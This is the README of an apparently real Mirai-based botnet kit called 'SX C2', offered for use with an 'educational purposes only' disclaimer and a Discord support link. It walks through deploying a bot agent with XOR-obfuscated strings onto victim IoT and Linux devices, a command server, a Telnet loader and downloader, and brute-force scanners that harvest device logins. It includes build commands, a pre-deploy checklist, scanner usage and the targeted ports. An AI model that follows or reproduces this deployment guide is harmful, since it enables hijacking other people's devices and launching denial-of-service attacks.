# SX C2
> Written by **SX Team**

A complete Mirai-based botnet C2 framework with three layers: **Bot** (agent on victim device) + **Server** (Go CNC) + **Client** (admin terminal).

```
┌─────────────────────────────────────────────────────────────┐
│                      SX C2 Architecture                     │
├─────────────────────────────────────────────────────────────┤
│                                                             │
│   [IoT / Router / Linux Server]                             │
│         Bot Agent (C, 12 architectures)                     │
│                    │                                        │
│                    │ TCP :1995                              │
│                    ▼                                        │
│            ┌───────────────┐  TCP :666  ┌───────────────┐  │
│            │   SX C2       │◄───────────│    Client     │  │
│            │   Server (Go) │            │  Linux / Win  │  │
│            └───────────────┘            └───────────────┘  │
│                    │                                        │
│                    │ HTTP :81                               │
│                    ▼                                        │
│               [REST API]                                    │
│                                                             │
│  [Scanner] → credential list → [Loader] → push bot binary  │
│                                                             │
└─────────────────────────────────────────────────────────────┘
```

---

## Documentation Index

| Component | README |
|-----------|--------|
| CNC Server | [`cnc/README.md`](cnc/README.md) |
| Bot Agent | [`bot/README.md`](bot/README.md) |
| Client | [`client/README.md`](client/README.md) |
| Loader | [`loader/README.md`](loader/README.md) |
| Tools | [`tools/README.md`](tools/README.md) |
| Scanner (C) | [`scanner/C/README.md`](scanner/C/README.md) |
| Scanner (Rust) | [`scanner/rust/README.md`](scanner/rust/README.md) |

---

## Project Structure

```
SX-C2/
├── README.md
│
├── bot/                    ← C agent, multi-architecture
│   ├── README.md
│   ├── main.c
│   ├── includes.h          ⚠ set CNC server IP here
│   ├── table.c             ⚠ XOR-encoded strings here
│   ├── attack.c / attack.h
│   ├── attack_tcp.c
│   ├── attack_udp.c
│   ├── antidebug.c
│   ├── killer.c
│   ├── resolv.c
│   ├── rand.c
│   ├── checksum.c
│   └── util.c
│
├── cnc/                    ← Go C2 server
│   ├── README.md
│   ├── setup.sh            ← dependency fetch + build
│   ├── main.go
│   ├── admin.go            ← login flow + command panel
│   ├── database.go         ← SQLite CRUD
│   ├── workers.go          ← live title bar (1s interval)
│   ├── colors.go           ← ANSI colors, ASCII banner
│   ├── attacks.go          ← attack parser + validator
│   ├── methods.go          ← method definitions
│   ├── api.go              ← HTTP REST API
│   ├── list.go             ← bot / session management
│   ├── master.go           ← :666 listener
│   ├── slaves.go           ← :1995 listener
│   ├── reader.go           ← terminal readline + history
│   ├── config.go           ← TOML parser
│   └── functions.go
│
├── client/                 ← Go client binary
│   ├── README.md
│   ├── main.go
│   ├── go.mod
│   └── build.sh            ← cross-compile Linux + Windows
│
├── loader/                 ← Telnet loader (C)
│   ├── README.md
│   └── src/
│       ├── main.c
│       ├── server.c
│       ├── connection.c
│       ├── binary.c
│       └── headers/
│           ├── includes.h  ⚠ set HTTP server IP here
│           └── ...
│
├── dlr/
│   └── main.c              ← tiny downloader stub (no libc)
│
├── tools/
│   ├── README.md
│   ├── xor.c               ← generate XOR-encoded strings
│   └── gen_keys.c          ← key generator
│
├── assets/
│   ├── server.toml         ⚠ server configuration
│   └── data.sql            ← SQLite (auto-created on first run)
│
└── build.sh                ← build all bot architectures
```

---

## Pre-Deploy Checklist

```
□ assets/server.toml      — ports configured
□ bot/includes.h          — CNC server IP set
□ bot/table.c             — XOR string regenerated with new IP
□ loader/includes.h       — HTTP server IP set
□ bot binaries in         /var/www/html/sx/
□ CNC built successfully  cd cnc && ./setup.sh
□ Bot built successfully  ./build.sh
□ Loader built            cd loader && gcc ...
□ Client built with IP    cd client && ./build.sh 1.2.3.4:666
□ Firewall open           ports 666, 1995, 80
□ Root password saved     (printed on first server run)
```

---

## System Requirements

### Server (Ubuntu/Debian recommended)

```bash
# Go 1.21+
wget https://go.dev/dl/go1.21.linux-amd64.tar.gz
tar -C /usr/local -xzf go1.21.linux-amd64.tar.gz
export PATH=$PATH:/usr/local/go/bin

# gcc + SQLite (required for go-sqlite3 CGO)
apt-get install -y gcc libsqlite3-dev

# Cross-compilers for bot builds
apt-get install -y \
    gcc gcc-multilib \
    gcc-arm-linux-gnueabi \
    gcc-mipsel-linux-gnu \
    gcc-powerpc-linux-gnu \
    gcc-m68k-linux-gnu \
    gcc-sh4-linux-gnu \
    gcc-sparc64-linux-gnu \
    upx-ucl \
    nginx
```

---

## Quick Start

```bash
# 1. Generate XOR string for your server IP
cd tools && gcc xor.c -o xor && ./xor "1.2.3.4" 15
# → paste output into bot/table.c

# 2. Set IP in bot/includes.h
# FAKE_CNC_ADDR  "1.2.3.4"

# 3. Build server
cd cnc && ./setup.sh

# 4. Build bots
cd .. && ./build.sh

# 5. Serve binaries
mkdir -p /var/www/html/sx && cp release/sx.* /var/www/html/sx/

# 6. Run server (save the root password printed!)
cd cnc && ./sx-c2

# 7. Build client with server IP
cd client && ./build.sh 1.2.3.4:666

# 8. Connect
./sx-client-linux   # or sx-client.exe on Windows
```

---

## Default Ports

| Port | Protocol | Purpose | Config location |
|------|----------|---------|-----------------|
| `666` | TCP | Admin / client terminal | `assets/server.toml` |
| `1995` | TCP | Bot connections | `assets/server.toml` |
| `81` | HTTP | REST API | `assets/server.toml` |
| `80` | HTTP | Bot binary server | nginx / apache |

---

## Firewall

```bash
ufw allow 666/tcp
ufw allow 1995/tcp
ufw allow 80/tcp
ufw allow 81/tcp   # only if API is needed externally
ufw enable
```


---

## Scanner

Two brute-force implementations that consume target lists and produce `ip:port:user:pass` credential files. Feed output directly to the Loader.

| Impl | Location | Platforms |
|------|----------|-----------|
| C (cross-platform) | [`scanner/C/`](scanner/C/README.md) | Linux, Windows (MinGW / MSVC) |
| Rust | [`scanner/rust/`](scanner/rust/README.md) | Linux, Windows, musl static |

---

### Scanner — Build

**C / Linux:**

```bash
cd scanner/C
make                # debug
make release        # native-tuned
make static         # fully static binary
```

**C / Windows (MinGW):**

```bat
cd scanner\C
build_mingw.bat
```

**C / Windows (MSVC, from Developer Command Prompt):**

```bat
cd scanner\C
build_windows.bat
```

**C / Cross-compile Linux → Windows:**

```bash
sudo apt install mingw-w64
cd scanner/C
make windows
```

Add this target to `scanner/C/Makefile` first:

```makefile
CC_WIN    = x86_64-w64-mingw32-gcc
CFLAGS_W  = -std=c11 -O2 -Wall -Iinclude -D_WIN32_WINNT=0x0601 -DWIN32_LEAN_AND_MEAN
LDFLAGS_W = -lws2_32 -static

windows:
	$(CC_WIN) $(CFLAGS_W) $(SRCS) -o SXIoTBrute.exe $(LDFLAGS_W)
	strip SXIoTBrute.exe
```

**Rust:**

```bash
cd scanner/rust
cargo build --release
# → target/release/SXIoTBrute
```

Rust cross-compile to Windows:

```bash
rustup target add x86_64-pc-windows-gnu
sudo apt install gcc-mingw-w64-x86-64
cargo build --release --target x86_64-pc-windows-gnu
```

---

### Scanner — Usage

```
SXIoTBrute [OPTIONS]

  --brt  <file>    Input file  (default: scanneds.txt)
  -out   <file>    Output file (default: bruted.txt)
  --workers <n>    Thread count (default: 50)
  --timeout <ms>   Socket timeout ms (default: 3000)
```

Input format (`scanneds.txt`) — one `ip:port` per line:

```
192.168.1.1:23
10.0.0.5:8080
172.16.0.1:2323
```

Output format (`bruted.txt`):

```
ip:port:user:pass
```

Standard run:

```bash
./SXIoTBrute --brt scanneds.txt -out bruted.txt
```

High thread count for large lists:

```bash
./SXIoTBrute --brt scanneds.txt -out bruted.txt --workers 200 --timeout 5000
```

Feed output to Loader directly:

```bash
cp bruted.txt ../loader/bruted.txt
```

---

### Scanner — Flow

```
scanneds.txt  (ip:port list)
      │
      ▼
  SXIoTBrute
      │  Telnet: IAC negotiation → login/pass prompts → shell verify
      │  HTTP:   probe auth type → Basic or Form → check response
      ▼
  bruted.txt  (ip:port:user:pass)
      │
      ▼
  Loader → push bot binary via Telnet
```

Supported ports:

| Protocol | Ports |
|----------|-------|
| Telnet   | 23, 2323, 7547, 48101, 23231, 7574 |
| HTTP     | 80–85, 8000, 8008, 8080–8090, 8181, 8443, 8888, 9000, 9090, 9999, 443, 4443 |

---

## License

This project is provided **for educational and research purposes only**.
The SX Team accepts no responsibility for any misuse or damage caused by this software.
By using this project you agree that you take full legal responsibility for your actions.
See [`LICENSE`](LICENSE) for full terms.

---

## Credits

[Credit to Atomic Mirai](https://github.com/AtomTM/Atomic-Mirai)

---

## Support

If you encounter any issues with the code, open a ticket in our Discord:

**[https://discord.gg/7xFkMg6apF](https://discord.gg/7xFkMg6apF)**